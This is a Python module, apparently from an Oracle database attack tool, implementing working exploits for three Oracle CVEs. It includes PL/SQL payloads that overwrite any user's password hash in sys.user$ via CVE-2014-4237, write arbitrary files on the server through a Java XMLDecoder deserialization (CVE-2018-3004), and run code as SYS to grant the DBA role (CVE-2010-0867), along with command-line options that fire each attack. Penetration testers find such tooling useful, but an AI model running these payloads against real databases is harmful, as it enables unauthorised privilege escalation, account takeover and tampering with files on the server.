import logging
from OracleDatabase import OracleDatabase
from Constants import *
from Utils import checkOptionsGivenByTheUser
from passlib.hash import oracle11 as oracle11
from passlib.hash import oracle10 as oracle10


class CVE_XXXX_YYYY (OracleDatabase):
	'''
	CVE-2014-4237 ? : A user authenticated can modify all tables who can select even if he can't modify them normally (no ALTER privilege)
	'''


	def __init__(self, args):
		'''
		Constructor
		'''
		logging.debug("CVE_XXXX_YYYY object created")
		OracleDatabase.__init__(self,args)
		self.args=args
		
	####################################################################################################################
	#											CVE_2014_4237
	#
	# A user authenticated can modify all tables who can select even if he can't modify them 
	# normally (no ALTER privilege on them)
	# https://twitter.com/gokhanatil/status/595853921479991297
	####################################################################################################################
	def exploit_CVE_2014_4237 (self, updateRequestNormal, updateRequestWithView):
		'''
		Returns:
		- True: current user can exploit this CVE
		- False: current user can not exploit this CVE"
		- None: impossible to known if vulnerable
		'''
		logging.info("Try to exploit the CVE-2014-4237 for doing this operation: {0}".format(updateRequestNormal))
		status = self.__execPLSQL__(updateRequestNormal)
		if isinstance(status, Exception):
			logging.info("The current user can NOT modify the table with a simple update request. It is a good news for testing if vulnerable!")
			logging.info('Testing if CVE-2014-4237 can be exploited by current user using the following SQL request: {0}'.format(updateRequestWithView))
			status = self.__execPLSQL__(updateRequestWithView)
			if isinstance(status, Exception):
				logging.info("Impossible to modify the table (not vulnerable to CVE-2014-4237): {0}".format(self.cleanError(status)))
				return False
			else : 
				logging.info("The current user can alter the table. Vulnerable to CVE-2014-4237.")
				return True
		else :
			logging.info("The current user can modify the table with a simple update request. Bad news for testing if vulnerable!")
			return None
			
	####################################################################################################################
	#											CVE_2018_3004
	#
	# Vulnerability in the Java VM component of Oracle Database Server. 
	# Supported versions that are affected are 11.2.0.4, 12.1.0.2,12.2.0.1 and 18.2. 
	# Difficult to exploit vulnerability allows low privileged attacker having Create Session, 
	# Create Procedure privilege with network access via multiple protocols to compromise Java VM. 
	# Successful attacks of this vulnerability can result in unauthorized access to critical data or 
	# complete access to all Java VM accessible data.
	# Privilege required : Create Session, Create Procedure
	# grant create session to user2;
	# http://obtruse.syfrtext.com/2018/07/oracle-privilege-escalation-via.html
	####################################################################################################################
	def exploit_CVE_2018_3004 (self, path, dataInFile):
		'''
		Returns:
		- True: current user can exploit this CVE
		- False: current user can not exploit this CVE
		- None: impossible to known if vulnerable
		'''
		DROP_REQ1 = "DROP JAVA SOURCE ExploitDecode"
		DROP_REQ2 = "DROP PROCEDURE exploitdecode"
		REQUEST_1 ="""CREATE OR REPLACE AND COMPILE JAVA SOURCE named ExploitDecode as
            import java.io.*;
            import java.beans.*;
            public class ExploitDecode{
                public static void input(String xml) throws InterruptedException, IOException {
                  XMLDecoder decoder = new XMLDecoder ( new ByteArrayInputStream(xml.getBytes()));
                  Object object = decoder.readObject();
                  System.out.println(object.toString());
                  decoder.close();      
                }
            };"""
		REQUEST_2 = """CREATE OR REPLACE PROCEDURE exploitdecode (p_xml IN VARCHAR2) IS
                       language java name 'ExploitDecode.input(java.lang.String)';
		"""
		REQUEST_EXPLOIT_CREATE_FILE = """BEGIN
                exploitdecode('
                <java class="java.beans.XMLDecoder" version="1.4.0" >
                   <object class="java.io.FileWriter">
                      <string>{0}</string>
                      <boolean>True</boolean>
                      <void method="write">
                         <string>{1}</string>
                      </void>
                      <void method="close" />
                   </object>
                </java>');
                END;
		"""#{0} path, {1}  data in file
		logging.info("Try to exploit the CVE-2018-3004 for creating a file on {0} with this data {1}".format(path, dataInFile))
		status = self.__execPLSQL__(REQUEST_1)
		if isinstance(status,Exception):
			logging.info("Impossible to create function to call java (step 1/3): {0}".format(self.cleanError(status)))
			return False
		logging.debug("First request executed successfully")
		status = self.__execPLSQL__(REQUEST_2)
		if isinstance(status,Exception):
			logging.info("Impossible to create procedure to call java (step 2/3): {0}".format(self.cleanError(status)))
			return False
		logging.debug("Second request executed successfully")
		status = self.__execPLSQL__(REQUEST_EXPLOIT_CREATE_FILE.format(path, dataInFile))
		if isinstance(status,Exception):
			logging.info("Impossible to execute procedure to create file (step 3/3): {0}".format(self.cleanError(status)))
			return False
		logging.debug("Exploit executed successfully")
		status = self.__execPLSQL__(DROP_REQ2)
		status = self.__execPLSQL__(DROP_REQ1)
		return True

	####################################################################################################################
	#											CVE_2010_0867
	#
	# DBMS_JAVA.SET_OUTPUT_TO_JAVA SQL injection / privilege escalation (David Litchfield, "Hacking Aurora").
	# A user with only CREATE SESSION can run arbitrary PL/SQL as SYS: the INITIALIZATION_STATEMENT argument of
	# SYS.DBMS_JAVA.SET_OUTPUT_TO_JAVA is executed with SYS privileges when the Java output sink is activated.
	# The sink is activated through the public SYS package DBMS_CDC_ISUBSCRIBE.INT_PURGE_WINDOW: an invalid
	# subscription name raises an expected ORA-29548, after the injected statement has already run as SYS.
	# Affected: Oracle 11g before the April 2010 CPU (fixed by that CPU).
	# Privilege required: CREATE SESSION only (+ public EXECUTE on DBMS_JAVA and DBMS_CDC_ISUBSCRIBE, default on 11g).
	# http://www.davidlitchfield.com/HackingAurora.pdf
	####################################################################################################################
	def exploit_CVE_2010_0867 (self, user=None, check=False):
		'''
		Exploit CVE-2010-0867: run PL/SQL as SYS through DBMS_JAVA.SET_OUTPUT_TO_JAVA.
		- check=False: grant the DBA role to `user` (default: current user).
		- check=True : only test the vulnerability with a benign SYS-only read (grants nothing).
		Returns:
		- True: DBA role granted (check=False) / vulnerable (check=True)
		- False: the exploit failed (not vulnerable or error)
		- None: `user` has the DBA role already (check=False only, can not tell)
		'''
		if user == None : user = self.args['user']
		SINK_ID = "ODAT_CVE_2010_0867"
		PROBE_MARKER = "ODAT_CVE_2010_0867_OK"
		# The injected PL/SQL runs as SYS. Single quotes are doubled because it is itself a SQL string literal.
		if check == True:
			# Benign proof: a SYS-only read (sys.user$ is unreadable to a low-privileged user) reported
			# back through the error channel with RAISE_APPLICATION_ERROR. Grants nothing, changes nothing.
			payload = ("DECLARE PRAGMA AUTONOMOUS_TRANSACTION; n NUMBER; BEGIN "
				"SELECT COUNT(*) INTO n FROM sys.user$; "
				"RAISE_APPLICATION_ERROR(-20001, ''{0}:''||n); END;").format(PROBE_MARKER)
		else:
			payload = ("DECLARE PRAGMA AUTONOMOUS_TRANSACTION; BEGIN "
				"EXECUTE IMMEDIATE ''GRANT DBA TO {0}''; COMMIT; END;").format(user)
		REQ_SET_SINK = ("DECLARE r VARCHAR2(32767); BEGIN r := SYS.DBMS_JAVA.SET_OUTPUT_TO_JAVA("
			"'{0}','oracle/aurora/rdbms/DbmsJava','SYS','writeOutputToFile','TEXT',"
			"NULL,NULL,NULL,NULL,0,1,1,1,1,0,'{1}',NULL); END;").format(SINK_ID, payload)#{0} sink id, {1} payload run as SYS
		# Neutralise the sink by overwriting it (same id, ALLOW_REPLACE=1) with an empty initialization statement.
		REQ_RESET_SINK = ("DECLARE r VARCHAR2(32767); BEGIN r := SYS.DBMS_JAVA.SET_OUTPUT_TO_JAVA("
			"'{0}','oracle/aurora/rdbms/DbmsJava','SYS','writeOutputToFile','TEXT',"
			"NULL,NULL,NULL,NULL,0,1,1,1,1,0,NULL,NULL); END;").format(SINK_ID)#{0} sink id
		REQ_TRIGGER = "BEGIN SYS.DBMS_CDC_ISUBSCRIBE.INT_PURGE_WINDOW('ODAT_NO_SUCH_SUB', SYSDATE); END;"
		if check == False:
			logging.info("Try to exploit CVE-2010-0867 to grant the DBA role to {0}".format(user))
			isDBA = self.hasThisRole('DBA', user)
			if isDBA == True:
				logging.info("{0} has the DBA role already. Nothing to do!".format(user))
				return None
			elif isDBA == None:
				logging.info("Impossible to know if {0} is DBA. Cancelling...".format(user))
				return False
		else:
			logging.info("Try to test CVE-2010-0867 with a benign SYS-only read (no privilege is granted)")
		logging.info("Installing the Java output sink ({0} payload)".format("benign test" if check == True else "'GRANT DBA'"))
		status = self.__execPLSQL__(REQ_SET_SINK)
		if isinstance(status, Exception):
			logging.info("Impossible to install the Java output sink (not vulnerable to CVE-2010-0867): {0}".format(self.cleanError(status)))
			return False
		logging.info("Triggering the sink via DBMS_CDC_ISUBSCRIBE.INT_PURGE_WINDOW (an ORA-29548 error is expected here)")
		triggerStatus = self.__execPLSQL__(REQ_TRIGGER)#expected to raise ORA-29548; the payload has already run as SYS by then
		logging.debug("Trying to neutralise the Java output sink (best effort; the sink is session-scoped anyway)")
		self.__execPLSQL__(REQ_RESET_SINK)
		if check == True:
			# Vulnerable iff our benign marker came back through the error channel (proves SYS execution).
			errText = self.cleanError(triggerStatus) if isinstance(triggerStatus, Exception) else ""
			if PROBE_MARKER in errText:
				logging.info("Vulnerable to CVE-2010-0867: the benign payload ran as SYS (marker returned)")
				return True
			else:
				logging.info("Not vulnerable to CVE-2010-0867 (the benign payload did not run as SYS)")
				return False
		isDBA = self.hasThisRole('DBA', user)
		if isDBA == True:
			logging.info("The DBA role has been granted to {0} with CVE-2010-0867".format(user))
			return True
		else:
			logging.info("The DBA role has NOT been granted to {0}".format(user))
			return False

	####################################################################################################################
	#											ALL FUNCTION
	####################################################################################################################
		
	def testAll (self):
		'''
		Test all CVE
		'''
		###### CVE_2014_4237 ######
		REQ_ALTER_AUDIT_ACTIONS_WITH_VIEW_FOR_CVE_2014_4237 = "update (with tmp as (select * from sys.AUDIT_ACTIONS) select * from tmp) set name='UNKNOWN' where action=0"
		REQ_ALTER_AUDIT_ACTIONS_FOR_CVE_2014_4237 = "update sys.AUDIT_ACTIONS set name='UNKNOWN' where action=0"
		self.args['print'].subtitle("Modify any table while/when he can select it only normally (CVE-2014-4237)?")
		status = self.exploit_CVE_2014_4237(updateRequestNormal=REQ_ALTER_AUDIT_ACTIONS_FOR_CVE_2014_4237, updateRequestWithView=REQ_ALTER_AUDIT_ACTIONS_WITH_VIEW_FOR_CVE_2014_4237)
		if status == True:
			logging.info("The current user can modify the table sys.AUDIT_ACTIONS for example while he can't modify it normally (no alter privilege)")
			self.args['print'].goodNews("OK")
		elif status == False:
			logging.info("The current user can't exploit this CVE")
			self.args['print'].badNews("KO")
		else:
			logging.info("Impossible to know if this database is vulnerable to this CVE because current user is too privileged")
			self.args['print'].unknownNews("Impossible to know")
		###### CVE-2018-3004 ######
		self.args['print'].subtitle("Create file on target (CVE-2018-3004)?")
		if self.remoteSystemIsWindows() == True:
			logging.info("The remote server is Windows")
			testPath, dataInFile = "testDJZDZLK.txt", "data"
		else:
			logging.info("The remote server is Linux")
			testPath, dataInFile = "/tmp/testDJZDZLK.txt", "data"
		logging.debug("Test path used: {0}".format(testPath))
		status = self.exploit_CVE_2018_3004(testPath, dataInFile)
		if status == True:
			logging.info("The current user can create a file on the target with CVE-2018-3004")
			self.args['print'].goodNews("OK")
		elif status == False:
			logging.info("The current user can not create a file on the target with CVE-2018-3004")
			self.args['print'].badNews("KO")
		else:
			logging.info("Impossible to know if this database is vulnerable to this CVE-2018-3004")
			self.args['print'].unknownNews("Impossible to know")
		###### CVE-2010-0867 ######
		self.args['print'].subtitle("Run PL/SQL as SYS via DBMS_JAVA.SET_OUTPUT_TO_JAVA, e.g. to grant DBA (CVE-2010-0867)?")
		# check=True uses a benign SYS-only read to prove the vulnerability without granting anything.
		status = self.exploit_CVE_2010_0867(check=True)
		if status == True:
			logging.info("The current user can run PL/SQL as SYS and could grant himself the DBA role with CVE-2010-0867")
			self.args['print'].goodNews("OK")
		else:
			logging.info("The current user can not exploit this CVE-2010-0867")
			self.args['print'].badNews("KO")

def runCVEXXXYYYModule(args):
	'''
	Run the CVE_XXXX_YYYY module
	'''
	if checkOptionsGivenByTheUser(args,["test-module","set-pwd-2014-4237","cve-2018-3004","cve-2010-0867"],checkAccount=False) == False : return EXIT_MISS_ARGUMENT
	cve = CVE_XXXX_YYYY(args)
	status = cve.connection(stopIfError=True)
	if args['test-module'] == True :
		cve.testAll()
	if args['set-pwd-2014-4237'] != None :
		hash11g = oracle11.encrypt(args['set-pwd-2014-4237'][1])
		hash10g = oracle10.encrypt(args['set-pwd-2014-4237'][1], user=args['set-pwd-2014-4237'][0])
		logging.info("hash11g('{2}')={0} & hash10g('{2}')={1}".format(hash11g, hash10g, args['set-pwd-2014-4237'][0]))
		REQ_ALTER_AUDIT_ACTIONS_WITH_VIEW_FOR_CVE_2014_4237 = "update (with tmp as (select * from sys.user$) select * from tmp) set password='{1}', SPARE4='{2}' where name='{0}'".format(args['set-pwd-2014-4237'][0], hash10g, hash11g)
		REQ_ALTER_AUDIT_ACTIONS_FOR_CVE_2014_4237 = "update sys.user$ set password='{1}', SPARE4='{2}' where name='{0}'".format(args['set-pwd-2014-4237'][0], hash10g, hash11g)
		args['print'].title("Modify password of '{0}' by these hashs '{1}' & '{2}' using CVE-2014-4237".format(args['set-pwd-2014-4237'][0],hash10g, hash11g))
		status = cve.exploit_CVE_2014_4237(updateRequestNormal=REQ_ALTER_AUDIT_ACTIONS_FOR_CVE_2014_4237, updateRequestWithView=REQ_ALTER_AUDIT_ACTIONS_WITH_VIEW_FOR_CVE_2014_4237)
		if status == True:
			cve.args['print'].goodNews("The password of '{0}' has been replaced by '{1}' by exploiting CVE-2014-4237. DB restart necessary!".format(args['set-pwd-2014-4237'][0],args['set-pwd-2014-4237'][1]))
		elif status == False:
			cve.args['print'].badNews("The password of '{0}' has NOT been replaced".format(args['set-pwd-2014-4237'][0]))
		elif status == None:
			cve.args['print'].goodNews("The password of '{0}' has been replaced. This CVE has not be used to do that (if it impacts this database). DB restart necessary!".format(args['set-pwd-2014-4237'][0]))
	if args['cve-2018-3004'] != None :
		args['print'].title("Create file {0} with {1} remotely using CVE-2018-3004".format(repr(args['cve-2018-3004'][0]), repr(args['cve-2018-3004'][1])))
		status = cve.exploit_CVE_2018_3004(args['cve-2018-3004'][0], args['cve-2018-3004'][1])
		if status == True:
			cve.args['print'].goodNews("The file {0} has been created on the target".format(args['cve-2018-3004'][0]))
		elif status == False:
			cve.args['print'].badNews("The file {0} has NOT been created on the target".format(args['cve-2018-3004'][0]))
		elif status == None:
			cve.args['print'].goodNews("Impossible to know if this database is vulnerable to this CVE-2018-3004")
	if args['cve-2010-0867'] == True :
		args['print'].title("Grant the DBA role to the current user ({0}) using CVE-2010-0867".format(args['user']))
		status = cve.exploit_CVE_2010_0867()
		if status == True:
			cve.args['print'].goodNews("The DBA role has been granted to {0} by exploiting CVE-2010-0867. Reconnect or 'SET ROLE DBA' to use it.".format(args['user']))
		elif status == False:
			cve.args['print'].badNews("The DBA role has NOT been granted to {0} (not vulnerable or error)".format(args['user']))
		elif status == None:
			cve.args['print'].unknownNews("{0} has the DBA role already".format(args['user']))
		
		
		
		
		
